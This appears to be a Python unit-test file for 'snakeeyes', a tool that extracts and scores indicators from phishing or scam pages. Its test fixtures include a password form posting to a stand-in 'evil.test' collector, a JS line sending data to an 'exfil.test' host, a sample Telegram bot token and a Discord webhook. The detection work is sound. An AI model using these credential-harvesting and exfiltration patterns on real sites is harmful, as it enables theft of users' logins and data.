import unittest

from bs4 import BeautifulSoup

from tests import _setup  # noqa: F401
from snakeeyes.artifact_extractor import ArtifactExtractor, ExtractionContext
from snakeeyes.models import Artifact, T
from snakeeyes.prioritizer import PrioritizationAlgorithm, label_for

TOKEN = "7312345678:AAFk3Lq9ZxW2mN8vB5cR7tYu1iOp6aSdF0g"


def extractor():
    return ArtifactExtractor("example.com", lambda h: h.endswith("example.com"))


def html_arts(html, url="https://example.com/login"):
    ctx = ExtractionContext(url=url, content=html, kind="html", soup=BeautifulSoup(html, "html.parser"))
    return extractor().extract(ctx)


def by_type(arts, t):
    return [a for a in arts if a.type == t]


class ExtractorTests(unittest.TestCase):
    def test_external_password_form(self):
        arts = html_arts('<form action="https://evil.test/collect.php" method="post"><input type="password" name="p"></form>')
        form = by_type(arts, T.FORM_ENDPOINT)[0]
        self.assertEqual(form.value, "https://evil.test/collect.php")
        self.assertTrue(form.meta["external"] and form.meta["has_password"])
        self.assertIn("credential", form.page_contexts)

    def test_comment_email_and_mailto(self):
        arts = html_arts('<!-- contact: ops.kit@gmail.com --><a href="mailto:Help@Evil.test?subject=x">m</a>')
        comps = {}
        for a in by_type(arts, T.EMAIL):
            comps.setdefault(a.value, set()).add(a.component)
        self.assertIn("html_comment", comps["ops.kit@gmail.com"])
        self.assertIn("mailto_link", comps["help@evil.test"])
        self.assertEqual(len(by_type(arts, T.COMMENT)), 1)

    def test_cloudflare_protected_email_is_decoded(self):
        key = 0x4B
        enc = f"{key:02x}" + "".join(f"{ord(c) ^ key:02x}" for c in "cs@evil.test")
        arts = html_arts(f'<a class="__cf_email__" data-cfemail="{enc}">[email protected]</a>')
        self.assertIn("cs@evil.test", [a.value for a in by_type(arts, T.EMAIL)])

    def test_phones_are_normalised_and_placeholders_ignored(self):
        arts = html_arts('<a href="tel:0813 7788 4421">c</a> <a href="https://wa.me/6285712906631">w</a> <p>0000000000</p>')
        phones = {a.value for a in by_type(arts, T.PHONE)}
        # tel: without a country code stays as written (digits only); wa.me always carries the international number
        self.assertEqual(phones, {"081377884421", "+6285712906631"})

    def test_tracking_ids(self):
        arts = html_arts("<script>gtag('config','UA-12345678-1');fbq('init','123456789012345');ga('GTM-ABC1234')</script>")
        vals = {a.value for a in by_type(arts, T.TRACKING)}
        self.assertTrue({"UA-12345678-1", "GTM-ABC1234", "fbpixel:123456789012345"} <= vals)

    def test_js_secrets_and_endpoints(self):
        js = (f'const t="{TOKEN}"; fetch("/api/send.php"); axios.post("https://exfil.test/in", d);'
              'const hook="https://discord.com/api/webhooks/112233445566778899/' + "A" * 68 + '";')
        ctx = ExtractionContext(url="https://example.com/app.js", content=js, kind="js", component="js_file")
        arts = extractor().extract(ctx)
        self.assertEqual(by_type(arts, T.TELEGRAM)[0].value, TOKEN)
        self.assertTrue(by_type(arts, T.TELEGRAM)[0].potential)
        self.assertEqual(len(by_type(arts, T.WEBHOOK)), 1)
        eps = {a.value for a in by_type(arts, T.JS_ENDPOINT)}
        self.assertIn("https://example.com/api/send.php", eps)
        self.assertIn("https://exfil.test/in", eps)

    def test_placeholder_and_noise_values_are_not_extracted(self):
        ctx = ExtractionContext(url="https://example.com/a.js", kind="js", component="js_file",
                                content='var apiKey = "YOUR_API_KEY_HERE_1234"; var v = "1.2.3.4"; // jquery 3.5.1.2')
        arts = extractor().extract(ctx)
        self.assertEqual(by_type(arts, T.API_KEY), [])
        self.assertEqual(by_type(arts, T.IP), [])

    def test_social_and_credit_strings(self):
        arts = html_arts('<a href="https://t.me/scam_help">t</a><footer>Developed by Abay Host | 2026</footer>')
        self.assertIn("telegram:scam_help", [a.value for a in by_type(arts, T.USERNAME)])
        self.assertIn("credit: Abay Host", [a.value for a in by_type(arts, T.METADATA)])


class PrioritizerTests(unittest.TestCase):
    def setUp(self):
        self.p = PrioritizationAlgorithm("example.com", {"example.com"})

    def score(self, **kw):
        base = dict(source_url="https://example.com/", component="html_body", method="m", snippet="s")
        base.update(kw)
        return self.p.apply(Artifact(**base))

    def test_thresholds(self):
        self.assertEqual([label_for(x) for x in (0, 19, 20, 39, 40, 59, 60, 79, 80, 100)],
                         ["low", "low", "medium-low", "medium-low", "medium", "medium", "medium-high", "medium-high", "high", "high"])

    def test_token_in_script_is_high(self):
        a = self.score(type=T.TELEGRAM, value=TOKEN, component="js_file")
        self.assertEqual(a.label, "high")
        self.assertTrue(any("base score" in r for r in a.reasons))

    def test_external_login_form_is_high_internal_is_lower(self):
        ext = self.score(type=T.FORM_ENDPOINT, value="https://evil.test/c", component="form_action", page_contexts=["credential"],
                         meta={"external": True, "has_password": True})
        internal = self.score(type=T.FORM_ENDPOINT, value="https://example.com/c", component="form_action", meta={"external": False})
        self.assertEqual(ext.label, "high")
        self.assertLess(internal.score, ext.score)

    def test_cdn_domain_is_noise(self):
        a = self.score(type=T.DOMAIN, value="cdn.jsdelivr.net", component="external_script")
        self.assertEqual(a.label, "low")

    def test_role_mailbox_below_freemail(self):
        free = self.score(type=T.EMAIL, value="john@gmail.com", component="html_comment")
        role = self.score(type=T.EMAIL, value="info@evil.test", component="html_body")
        self.assertGreater(free.score, role.score)

    def test_placeholder_phone_penalised(self):
        real = self.score(type=T.PHONE, value="+6281377884421", component="tel_link")
        fake = self.score(type=T.PHONE, value="+441234567890", component="tel_link")
        self.assertGreater(real.score, fake.score)

    def test_every_score_is_explained_and_clamped(self):
        a = self.score(type=T.TELEGRAM, value=TOKEN, component="js_file", page_contexts=["credential"])
        self.assertTrue(0 <= a.score <= 100 and a.reasons)


if __name__ == "__main__":
    unittest.main()
